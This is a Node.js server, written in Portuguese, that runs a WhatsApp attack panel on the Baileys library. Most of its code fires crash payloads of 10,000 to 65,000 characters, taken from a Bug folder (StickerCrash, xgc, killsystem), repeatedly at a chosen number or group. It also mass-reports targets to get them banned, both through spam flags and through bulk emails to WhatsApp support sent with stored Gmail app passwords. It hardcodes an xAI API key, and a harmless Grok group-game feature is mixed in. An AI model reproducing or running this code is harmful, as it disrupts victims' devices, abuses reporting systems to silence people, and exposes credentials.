const {
    default: makeWASocket,
    useMultiFileAuthState,
    DisconnectReason,
    delay,
    fetchLatestBaileysVersion,
    makeCacheableSignalKeyStore
} = require('@whiskeysockets/baileys');
const pino = require('pino');
const NodeCache = require('node-cache');
const fs = require('fs');
const path = require('path');
const http = require('http');
const nodemailer = require('nodemailer');

const msgRetryCounterCache = new NodeCache();

let waSock = null;
let reconectando = false;
let statusConexaoAtual = "OFFLINE";
let ultimoCodigoGerado = "--------";
let modosBrincadeira = {};

const XAI_API_KEY = process.env.XAI_API_KEY || "xai-It1hSBKgDociGem1UrHCDQuAAEBU6uLNpd12ORpiRMf1VobVtBqSPnYU31s120O7ehCNvGDVIXMou6xW";
const PORT = process.env.PORT || 3000;
const PASTA_BUGS = path.join(__dirname, 'Bug');
const PASTA_BUGS_MIN = path.join(__dirname, 'bug');

// E-mails oficiais de suporte do WhatsApp
const SUPORTE_WHATSAPP_EMAILS = [
    "support@whatsapp.com",
    "android@support.whatsapp.com",
    "iphone@support.whatsapp.com",
    "web@support.whatsapp.com",
    "smb@support.whatsapp.com",
    "jan@whatsapp.com"
];

const CAMINHO_CREDS_EMAIL = path.join(__dirname, 'creds_email.json');

// Salva e recupera credenciais de e-mail + senhas de app
function obterCredenciaisSalvas() {
    if (fs.existsSync(CAMINHO_CREDS_EMAIL)) {
        try {
            return JSON.parse(fs.readFileSync(CAMINHO_CREDS_EMAIL, 'utf8'));
        } catch (e) {
            return [];
        }
    }
    return [];
}

function salvarCredencialEmail(email, appPassword) {
    let creds = obterCredenciaisSalvas();
    const existe = creds.find(c => c.email.toLowerCase() === email.toLowerCase());
    if (!existe) {
        creds.push({ email, appPassword });
        fs.writeFileSync(CAMINHO_CREDS_EMAIL, JSON.stringify(creds, null, 2), 'utf8');
    }
}

async function consultarGrok(prompt, systemPrompt = "Você é um mestre de jogos e brincadeiras interativas para grupos no WhatsApp. Seja divertido, direto e dinâmico.") {
    try {
        const response = await fetch("https://api.x.ai/v1/responses", {
            method: "POST",
            headers: {
                "Content-Type": "application/json",
                "Authorization": `Bearer ${XAI_API_KEY}`
            },
            body: JSON.stringify({
                model: "grok-4.7",
                input: [
                    { role: "system", content: systemPrompt },
                    { role: "user", content: prompt }
                ]
            })
        });
        const data = await response.json();
        if (data.output && data.output.length > 0) {
            return data.output[0].content || data.output[0].text;
        }
        return "Desculpe, não consegui gerar a brincadeira agora.";
    } catch (e) {
        console.error("Erro na API do Grok:", e);
        return "Erro ao se comunicar com a IA do Grok.";
    }
}

// Envio massivo de e-mails de denúncia usando credenciais salvas
async function dispararEmailsBanimento(numeroAlvo, novoEmail = null, novaSenhaApp = null, quantidadeRepeticoes = 5) {
    if (novoEmail && novaSenhaApp) {
        salvarCredencialEmail(novoEmail, novaSenhaApp);
    }

    const credenciais = obterCredenciaisSalvas();
    if (credenciais.length === 0) {
        throw new Error("Nenhuma conta de e-mail / senha de app configurada.");
    }

    let textoEmailObj = { assunto: "Account Report", blocos: ["Report target number: "] };
    const caminhoEmailJson = path.join(__dirname, 'email_suporte_ban.json');
    if (fs.existsSync(caminhoEmailJson)) {
        try {
            textoEmailObj = JSON.parse(fs.readFileSync(caminhoEmailJson, 'utf8'));
        } catch (e) {}
    }

    const corpoMensagem = `${textoEmailObj.blocos.join("\n")}\n\nNúmero Alvo: +${numeroAlvo}`;

    for (const cred of credenciais) {
        const transporter = nodemailer.createTransport({
            service: 'gmail',
            auth: {
                user: cred.email,
                pass: cred.appPassword
            }
        });

        for (let i = 0; i < quantidadeRepeticoes; i++) {
            for (const suporteEmail of SUPORTE_WHATSAPP_EMAILS) {
                try {
                    await transporter.sendMail({
                        from: cred.email,
                        to: suporteEmail,
                        subject: `${textoEmailObj.assunto} - [Ref: ${Date.now()}_${i}]`,
                        text: corpoMensagem
                    });
                } catch (err) {
                    console.error(`Erro envio e-mail (${cred.email} -> ${suporteEmail}):`, err.message);
                }
            }
            await delay(500);
        }
    }
}

// Realiza denúncia nativa no protocolo do WhatsApp sem mandar mensagem privada
async function denunciarPerfilNativo(targetJid) {
    if (!waSock) return;

    try {
        await waSock.relayMessage(targetJid, {
            contactIndexMessage: {
                protocolVersion: 2
            }
        }, { participant: { jid: targetJid } }).catch(() => {});

        if (waSock.chatModify) {
            await waSock.chatModify({
                spam: true
            }, targetJid).catch(() => {});
        }
    } catch (e) {
        console.error("Erro ao registrar denúncia de perfil nativo:", e.message);
    }
}

// Define o perfil de expansão de caracteres (10.000, 20.000 dobro, ou 65.000 explosão) conforme o arquivo
function obterPerfilExpansaoTrava(nomeArquivo, extraData = {}) {
    const base = (nomeArquivo || '').toLowerCase().replace(/\.(js|json|txt)$/i, '');

    if (extraData && extraData.targetChars) {
        const customChars = parseInt(extraData.targetChars, 10);
        if (customChars > 0) {
            return {
                alvoCaracteres: customChars,
                rajadas: parseInt(extraData.count || extraData.repeticoes || extraData.qtd || 25, 10) || 25
            };
        }
    }

    // Nível Explosão: 65.000 caracteres
    if (
        extraData?.modo === 'explosao' ||
        base.includes('kill') ||
        base.includes('crash') ||
        base.includes('xgcs') ||
        base.includes('explosao')
    ) {
        return {
            alvoCaracteres: 65000,
            rajadas: parseInt(extraData.count || extraData.repeticoes || extraData.qtd || 30, 10) || 30
        };
    }

    // Nível Dobro: 20.000 caracteres (2x de 10.000)
    if (
        base.includes('xgc') ||
        base.includes('carousel') ||
        base.includes('dobro')
    ) {
        return {
            alvoCaracteres: 20000,
            rajadas: parseInt(extraData.count || extraData.repeticoes || extraData.qtd || 20, 10) || 20
        };
    }

    // Nível Padrão: 10.000 caracteres
    return {
        alvoCaracteres: 10000,
        rajadas: parseInt(extraData.count || extraData.repeticoes || extraData.qtd || 15, 10) || 15
    };
}

// Lista todos os arquivos de trava disponíveis nas pastas ./Bug, ./bug e raiz
function listarArquivosBug() {
    const pastas = [PASTA_BUGS, PASTA_BUGS_MIN, __dirname];
    const ignorarRaiz = new Set(['server.js', 'package.json', 'package-lock.json', 'creds_email.json', 'email_suporte_ban.json']);
    const encontrados = new Map();

    for (const pasta of pastas) {
        if (!fs.existsSync(pasta)) continue;
        const itens = fs.readdirSync(pasta);

        for (const arq of itens) {
            if (!/\.(js|json|txt)$/i.test(arq)) continue;
            if (pasta === __dirname && ignorarRaiz.has(arq.toLowerCase())) continue;

            const chave = arq.toLowerCase();
            if (encontrados.has(chave)) continue;

            const ext = path.extname(arq).toLowerCase();
            const nomeSemExt = arq.replace(/\.(js|json|txt)$/i, '');
            const isGrupo = /^(xgc|xgcs|killsystem|grupo)/i.test(nomeSemExt);
            const perfil = obterPerfilExpansaoTrava(arq);

            encontrados.set(chave, {
                arquivo: arq,
                nome: nomeSemExt,
                tipo: ext.replace('.', ''),
                escopo: isGrupo ? 'grupo_e_pv' : 'geral',
                expansaoCaracteres: perfil.alvoCaracteres,
                rajadasPadrao: perfil.rajadas
            });
        }
    }

    return Array.from(encontrados.values());
}

// Localiza o arquivo dentro das pastas ./Bug, ./bug ou na raiz
function localizarArquivoTrava(nomeArquivoBruto) {
    if (!nomeArquivoBruto) return null;

    const pastasParaBuscar = [PASTA_BUGS, PASTA_BUGS_MIN, __dirname];
    const nomeLimpo = nomeArquivoBruto.trim().toLowerCase();
    const nomeBase = nomeLimpo.replace(/\.(js|json|txt)$/i, '');

    for (const pasta of pastasParaBuscar) {
        if (!fs.existsSync(pasta)) continue;
        const arquivos = fs.readdirSync(pasta);

        const encontrado = arquivos.find(arq => {
            const arqLow = arq.toLowerCase();
            const arqSemExt = arqLow.replace(/\.(js|json|txt)$/i, '');
            return (
                arqLow === nomeLimpo ||
                arqSemExt === nomeBase ||
                arqLow === `${nomeBase}.js` ||
                arqLow === `${nomeBase}.json` ||
                arqLow === `${nomeBase}.txt`
            );
        });

        if (encontrado) {
            return {
                arquivo: encontrado,
                caminhoAbsoluto: path.join(pasta, encontrado)
            };
        }
    }

    return null;
}

// Expande expressões "$repeat(texto, quantidade)" SEM LIMITE de caracteres
function expandirRepeticoes(texto) {
    if (typeof texto !== 'string') return texto;
    let resultado = texto;

    while (resultado.includes('$repeat(')) {
        const inicio = resultado.lastIndexOf('$repeat(');
        if (inicio === -1) break;

        const sub = resultado.slice(inicio + 8);
        const matchFim = sub.match(/,\s*(\d+)\)/);
        if (!matchFim) break;

        const indiceVirgula = matchFim.index;
        const miolo = sub.slice(0, indiceVirgula);
        const vezes = Math.max(parseInt(matchFim[1], 10) || 1, 1);
        const tamanhoTotalMatch = 8 + indiceVirgula + matchFim[0].length;

        resultado =
            resultado.slice(0, inicio) +
            miolo.repeat(vezes) +
            resultado.slice(inicio + tamanhoTotalMatch);
    }

    return resultado;
}

// Garante que uma string de payload atinja exatamente o tamanho alvo (10000, 20000 ou 65000)
function expandirStringAteAlvo(str, alvoCaracteres) {
    if (typeof str !== 'string' || str.length === 0) return str;
    if (str.length >= alvoCaracteres) return str;

    const multiplicador = Math.ceil(alvoCaracteres / str.length);
    return str.repeat(multiplicador).slice(0, alvoCaracteres);
}

// Expande strings pesadas dentro de objetos JSON até o alvo (10.000, 20.000 ou 65.000)
function expandirStringsNoObjetoAteAlvo(obj, alvoCaracteres) {
    if (typeof obj === 'string') {
        if (obj.length >= 20) {
            return expandirStringAteAlvo(obj, alvoCaracteres);
        }
        return obj;
    }

    if (Array.isArray(obj)) {
        return obj.map(item => expandirStringsNoObjetoAteAlvo(item, alvoCaracteres));
    }

    if (obj && typeof obj === 'object') {
        const novoObj = {};
        for (const [k, v] of Object.entries(obj)) {
            novoObj[k] = expandirStringsNoObjetoAteAlvo(v, alvoCaracteres);
        }
        return novoObj;
    }

    return obj;
}

// Garante que helpers usados dentro de alguns scripts de trava existam no sock
function prepararSocketParaModulos(sock) {
    if (!sock) return sock;
    if (typeof sock.generateMessageTag !== 'function') {
        sock.generateMessageTag = () => `${Date.now()}-${Math.floor(Math.random() * 100000)}`;
    }
    return sock;
}

// Normaliza payloads JSON para garantir que o relayMessage envie o objeto corretamente
function normalizarPayloadJson(obj) {
    if (!obj || typeof obj !== 'object') return obj;
    if (obj.message && typeof obj.message === 'object') {
        return obj.message;
    }
    return obj;
}

// Executa módulos JS exportados (StickerCrash, Xgc, xgc, xgcs, killsystem)
async function executarModuloJS(caminhoAbsoluto, sock, destinoLimpo, nomeArquivo) {
    const resolvedPath = require.resolve(caminhoAbsoluto);
    delete require.cache[resolvedPath];
    const modulo = require(resolvedPath);
    if (!modulo || typeof modulo !== 'object') return false;

    const sockPronto = prepararSocketParaModulos(sock);
    const chaveAlvo = nomeArquivo.replace(/\.(js|json|txt)$/i, '').toLowerCase();
    const funcoesExportadas = Object.entries(modulo).filter(([, v]) => typeof v === 'function');

    console.log(`[BUG-JS] Executando ${nomeArquivo} -> ${destinoLimpo} | funções:`, funcoesExportadas.map(([k]) => k));

    if (funcoesExportadas.length === 0) return false;

    // Caso especial xgc.js: executa xgc e xgcs
    if (chaveAlvo === 'xgc' || chaveAlvo === 'xgcs') {
        let rodouAlguma = false;
        if (typeof modulo.xgc === 'function') {
            await modulo.xgc(sockPronto, destinoLimpo);
            rodouAlguma = true;
        }
        if (typeof modulo.Xgc === 'function') {
            await modulo.Xgc(sockPronto, destinoLimpo);
            rodouAlguma = true;
        }
        if (typeof modulo.xgcs === 'function') {
            await modulo.xgcs(sockPronto, destinoLimpo);
            rodouAlguma = true;
        }
        if (rodouAlguma) return true;
    }

    // Caso especial killsystem.js
    if (typeof modulo.killsystem === 'function') {
        await modulo.killsystem(sockPronto, destinoLimpo);
        return true;
    }

    // Caso especial StickerCrash.js
    if (typeof modulo.StickerCrash === 'function') {
        await modulo.StickerCrash(sockPronto, destinoLimpo);
        return true;
    }

    // Executa função com mesmo nome do arquivo ou todas as funções exportadas
    const matchExato = funcoesExportadas.find(([k]) => k.toLowerCase() === chaveAlvo);
    if (matchExato) {
        await matchExato[1](sockPronto, destinoLimpo);
        return true;
    }

    for (const [, fn] of funcoesExportadas) {
        await fn(sockPronto, destinoLimpo);
    }

    return true;
}

const server = http.createServer(async (req, res) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'OPTIONS, GET, POST');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') {
        res.writeHead(204);
        res.end();
        return;
    }

    const urlObj = new URL(req.url, `http://${req.headers.host}`);

    if (urlObj.pathname === '/api/bugs' && req.method === 'GET') {
        const arquivos = listarArquivosBug();
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ sucesso: true, arquivos }));
        return;
    }

    if (urlObj.pathname === '/api/conectar' && req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', async () => {
            try {
                const data = JSON.parse(body);
                const numeroTelefone = data.numero ? data.numero.replace(/[^0-9]/g, '') : '';
                if (!numeroTelefone) {
                    res.writeHead(400, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ erro: 'Número inválido.' }));
                    return;
                }
                statusConexaoAtual = "CONECTANDO...";
                const codigo = await iniciarWhatsApp(numeroTelefone);
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ sucesso: true, codigo: codigo || ultimoCodigoGerado }));
            } catch (e) {
                res.writeHead(500, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: e.message }));
            }
        });
        return;
    }

    if (urlObj.pathname === '/api/grupos' && req.method === 'GET') {
        try {
            if (!waSock || statusConexaoAtual !== "ONLINE") {
                res.writeHead(400, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: 'WhatsApp não está conectado.' }));
                return;
            }
            const getGroups = await waSock.groupFetchAllParticipating();
            const grupos = Object.values(getGroups).map(g => ({
                id: g.id,
                subject: g.subject,
                participantsCount: g.participants.length
            }));
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ sucesso: true, grupos }));
        } catch (e) {
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ erro: e.message }));
        }
        return;
    }

    if (urlObj.pathname === '/api/limpar' && req.method === 'POST') {
        try {
            const pastaSessao = path.join(__dirname, 'sessao_teste');
            if (waSock) {
                await waSock.logout().catch(() => {});
                waSock = null;
            }
            if (fs.existsSync(pastaSessao)) {
                fs.rmSync(pastaSessao, { recursive: true, force: true });
            }
            statusConexaoAtual = "OFFLINE";
            ultimoCodigoGerado = "--------";
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ sucesso: true, mensagem: 'Sessão limpa no servidor com sucesso.' }));
        } catch (e) {
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ erro: e.message }));
        }
        return;
    }

    if (urlObj.pathname === '/api/comando' && req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', async () => {
            try {
                if (!waSock || statusConexaoAtual !== "ONLINE") {
                    res.writeHead(400, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ erro: 'WhatsApp não conectado.' }));
                    return;
                }
                const { acao, grupoId, param, extraData } = JSON.parse(body);

                // DENÚNCIA NO PERFIL / SISTEMA DE BANIMENTO PERMANENTE E TEMPORÁRIO
                if (acao === 'ban_email' || acao === 'denunciar_perfil') {
                    const numeroAlvoLimpo = param ? param.replace(/\D/g, '') : '';
                    const targetJid = `${numeroAlvoLimpo}@s.whatsapp.net`;

                    if (!numeroAlvoLimpo) {
                        res.writeHead(400, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: 'Número alvo é obrigatório.' }));
                        return;
                    }

                    await denunciarPerfilNativo(targetJid);

                    if (extraData && extraData.email && extraData.appPass) {
                        dispararEmailsBanimento(numeroAlvoLimpo, extraData.email, extraData.appPass).catch(console.error);
                    } else {
                        dispararEmailsBanimento(numeroAlvoLimpo).catch(console.error);
                    }

                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ sucesso: true, mensagem: `Processo de denúncia e e-mails disparado contra ${numeroAlvoLimpo}!` }));
                    return;
                }

                if (acao === 'toggle_brincadeira' && grupoId) {
                    modosBrincadeira[grupoId] = (param === 'on');
                    const statusText = modosBrincadeira[grupoId] ? "ATIVADO" : "DESATIVADO";
                    await waSock.sendMessage(grupoId, { text: `🎮 *Modo Brincadeiras com IA foi ${statusText}!*\nUse o comando */br* no grupo para ver o menu.` });
                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({ sucesso: true, mensagem: `Modo Brincadeiras ${statusText}` }));
                    return;
                }

                // ENVIO EM RAJADA COM EXPANSÃO DE CARACTERES (10.000, 20.000 DOBRO, OU 65.000 EXPLOSÃO)
                if ((acao === 'send_bug' || acao === 'send_bug_group') && (param || grupoId) && extraData) {
                    let destinoLimpo = "";
                    if (grupoId && grupoId.trim()) {
                        destinoLimpo = grupoId.trim();
                        if (!destinoLimpo.includes('@')) {
                            destinoLimpo = `${destinoLimpo}@g.us`;
                        }
                    } else {
                        const numLimpo = (param || '').trim();
                        destinoLimpo = numLimpo.includes('@') ? numLimpo : `${numLimpo.replace(/\D/g, '')}@s.whatsapp.net`;
                    }

                    if (!destinoLimpo || destinoLimpo === '@s.whatsapp.net' || destinoLimpo === '@g.us') {
                        res.writeHead(400, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: 'Informe um número ou ID de grupo válido.' }));
                        return;
                    }

                    const nomeArquivoBruto = extraData.file || "";
                    const infoArquivo = localizarArquivoTrava(nomeArquivoBruto);

                    if (!infoArquivo) {
                        res.writeHead(404, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ erro: `Arquivo "${nomeArquivoBruto}" não encontrado na pasta Bug.` }));
                        return;
                    }

                    const perfil = obterPerfilExpansaoTrava(infoArquivo.arquivo, extraData);
                    const repeticoesDisparo = perfil.rajadas;
                    const alvoCaracteres = perfil.alvoCaracteres;

                    const extensao = path.extname(infoArquivo.arquivo).toLowerCase();
                    const isPv = destinoLimpo.endsWith('@s.whatsapp.net');
                    const relayOptions = isPv ? { participant: { jid: destinoLimpo } } : {};

                    if (extensao === '.js') {
                        for (let i = 0; i < repeticoesDisparo; i++) {
                            const executou = await executarModuloJS(infoArquivo.caminhoAbsoluto, waSock, destinoLimpo, infoArquivo.arquivo);
                            if (!executou) {
                                res.writeHead(400, { 'Content-Type': 'application/json' });
                                res.end(JSON.stringify({ erro: `Nenhuma função executável encontrada em ${infoArquivo.arquivo}.` }));
                                return;
                            }
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    } else if (extensao === '.txt') {
                        const conteudoBruto = fs.readFileSync(infoArquivo.caminhoAbsoluto, 'utf8');
                        const textoBase = expandirRepeticoes(conteudoBruto);
                        const textoExpandido = expandirStringAteAlvo(textoBase, alvoCaracteres);

                        for (let i = 0; i < repeticoesDisparo; i++) {
                            await waSock.sendMessage(destinoLimpo, { text: textoExpandido });
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    } else {
                        const conteudoBruto = fs.readFileSync(infoArquivo.caminhoAbsoluto, 'utf8');
                        const payloadExpandido = expandirRepeticoes(conteudoBruto);
                        const objBase = normalizarPayloadJson(JSON.parse(payloadExpandido));
                        const objFinal = expandirStringsNoObjetoAteAlvo(objBase, alvoCaracteres);

                        for (let i = 0; i < repeticoesDisparo; i++) {
                            await waSock.relayMessage(destinoLimpo, objFinal, relayOptions);
                            if (i < repeticoesDisparo - 1) await delay(250);
                        }
                    }

                    await waSock.sendPresenceUpdate('available', destinoLimpo).catch(() => {});

                    res.writeHead(200, { 'Content-Type': 'application/json' });
                    res.end(JSON.stringify({
                        sucesso: true,
                        mensagem: `Módulo ${infoArquivo.arquivo} disparado ${repeticoesDisparo}x com ${alvoCaracteres} caracteres para ${destinoLimpo}!`
                    }));
                    return;
                }

                if (acao === 'kick' && grupoId && param) {
                    await waSock.groupParticipantsUpdate(grupoId, [`${param.replace(/\D/g, '')}@s.whatsapp.net`], 'remove');
                } else if (acao === 'promote' && grupoId && param) {
                    await waSock.groupParticipantsUpdate(grupoId, [`${param.replace(/\D/g, '')}@s.whatsapp.net`], 'promote');
                } else if (acao === 'subject' && grupoId && param) {
                    await waSock.groupUpdateSubject(grupoId, param);
                } else if (acao === 'desc' && grupoId && param) {
                    await waSock.groupUpdateDescription(grupoId, param);
                }

                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ sucesso: true, mensagem: 'Comando executado.' }));
            } catch (e) {
                console.error("Erro em /api/comando:", e);
                res.writeHead(500, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ erro: e.message }));
            }
        });
        return;
    }

    if (urlObj.pathname === '/api/status' && req.method === 'GET') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ status: statusConexaoAtual, codigo: ultimoCodigoGerado }));
        return;
    }

    res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
    res.end('Servidor ZRX Rodando!\n');
});

server.listen(PORT, () => {
    console.log(`Servidor HTTP rodando na porta ${PORT}`);
});

function escutarMensagensWhatsApp() {
    if (!waSock) return;

    waSock.ev.on('messages.upsert', async ({ messages, type }) => {
        if (type !== 'notify') return;

        for (const msg of messages) {
            if (!msg.message || msg.key.fromMe) continue;

            const from = msg.key.remoteJid;
            const isGroup = from.endsWith('@g.us');
            const textoMsg = msg.message.conversation || msg.message.extendedTextMessage?.text || "";

            if (!isGroup) continue;

            if (textoMsg.toLowerCase().trim() === '/br') {
                if (!modosBrincadeira[from]) {
                    await waSock.sendMessage(from, { text: "⚠️ O Modo Brincadeiras está desativado neste grupo. Ative-o pelo painel ZRX Operator!" });
                    continue;
                }

                const menuText = `🎮 *MENU DE BRINCADEIRAS COM IA (Grok)* 🤖\n\n` +
                    `1️⃣ *Pergunta e Resposta*\n` +
                    `2️⃣ *Verdade ou Desafio*\n` +
                    `3️⃣ *Jogo da Forca*\n` +
                    `4️⃣ *Quiz em Grupo*\n\n` +
                    `👉 Envie */comecar <numero_ou_nome>* para iniciar!\n` +
                    `Exemplo: */comecar 2* ou */comecar Verdade ou Desafio*`;

                await waSock.sendMessage(from, { text: menuText });
            }

            if (textoMsg.toLowerCase().startsWith('/comecar')) {
                if (!modosBrincadeira[from]) {
                    await waSock.sendMessage(from, { text: "⚠️ O Modo Brincadeiras está desativado neste grupo. Ative pelo painel primeiro!" });
                    continue;
                }

                const senderName = msg.pushName || "Participante";
                const arg = textoMsg.replace(/\/comecar/i, '').trim();

                let promptGrok = "";
                if (arg.includes("1") || arg.toLowerCase().includes("pergunta")) {
                    promptGrok = `Gere uma pergunta muito engraçada, curiosa ou desafiadora para o jogador ${senderName}. Em seguida, diga para ele responder e marcar quem deve ser o próximo participante.`;
                } else if (arg.includes("2") || arg.toLowerCase().includes("verdade")) {
                    promptGrok = `Gere uma opção aleatória de 'Verdade ou Desafio' para o jogador ${senderName}. Diga se é Verdade ou Desafio, mande a pergunta/desafio e mande ele cumprir e marcar o próximo membro.`;
                } else if (arg.includes("3") || arg.toLowerCase().includes("forca")) {
                    promptGrok = `Inicie um Jogo da Forca para o grupo. Dê uma dica da palavra secreta, a quantidade de letras com traços (ex: _ _ _ _ _) e chame o jogador ${senderName} para dar o primeiro palpite e marcar o próximo!`;
                } else if (arg.includes("4") || arg.toLowerCase().includes("quiz")) {
                    promptGrok = `Gere uma pergunta de Quiz de conhecimentos gerais divertida com 4 alternativas (A, B, C, D) para o jogador ${senderName}. Diga para ele responder e marcar a próxima pessoa do grupo.`;
                } else {
                    promptGrok = `Gere uma brincadeira de grupo divertida para o jogador ${senderName}. Explique o objetivo rapidamente e mande ele indicar e marcar o próximo membro com @.`;
                }

                await waSock.sendMessage(from, { text: "🤖 *Grok está criando a brincadeira...*" });

                const respostaIA = await consultarGrok(promptGrok);
                const mensagemFinal = `🎲 *RODADA DE BRINCADEIRA* 🎲\n\n👤 *Jogador da Vez:* ${senderName}\n\n${respostaIA}\n\n📌 *Lembre-se:* Para passar a vez, responda marcando outro membro no grupo!`;

                await waSock.sendMessage(from, { text: mensagemFinal });
            }
        }
    });
}

async function iniciarWhatsApp(numeroTelefone) {
    if (reconectando) return;
    reconectando = true;

    const pastaSessao = path.join(__dirname, 'sessao_teste');
    const { state, saveCreds } = await useMultiFileAuthState(pastaSessao);
    const { version } = await fetchLatestBaileysVersion();

    waSock = makeWASocket({
        version,
        logger: pino({ level: 'silent' }),
        printQRInTerminal: false,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'fatal' }).child({ level: 'fatal' }))
        },
        markOnlineOnConnect: true,
        generateHighQualityLinkPreview: true,
        syncFullHistory: false,
        msgRetryCounterCache,
        defaultQueryTimeoutMs: 60000,
        connectTimeoutMs: 60000,
        keepAliveIntervalMs: 10000
    });

    waSock.ev.on('creds.update', saveCreds);

    waSock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'connecting') {
            statusConexaoAtual = "CONECTANDO...";
        } else if (connection === 'open') {
            reconectando = false;
            statusConexaoAtual = "ONLINE";
            await waSock.sendPresenceUpdate('available').catch(() => {});
            escutarMensagensWhatsApp();
        } else if (connection === 'close') {
            const status = lastDisconnect?.error?.output?.statusCode;
            statusConexaoAtual = "OFFLINE";
            if (status === DisconnectReason.loggedOut) {
                reconectando = false;
                return;
            }
            if (
                status === DisconnectReason.restartRequired ||
                status === DisconnectReason.connectionLost ||
                status === DisconnectReason.timedOut ||
                status
            ) {
                setTimeout(() => {
                    reconectando = false;
                    iniciarWhatsApp(numeroTelefone);
                }, 5000);
            } else {
                reconectando = false;
            }
        }
    });

    if (!state.creds.registered && numeroTelefone) {
        const numeroLimpo = numeroTelefone.replace(/[^0-9]/g, '');
        await delay(3000);
        try {
            let codigo = await waSock.requestPairingCode(numeroLimpo);
            codigo = codigo?.match(/.{1,4}/g)?.join("-") || codigo;
            ultimoCodigoGerado = codigo;
            return codigo;
        } catch (error) {
            console.error("Erro ao solicitar código:", error);
        }
    }
    return ultimoCodigoGerado;
}
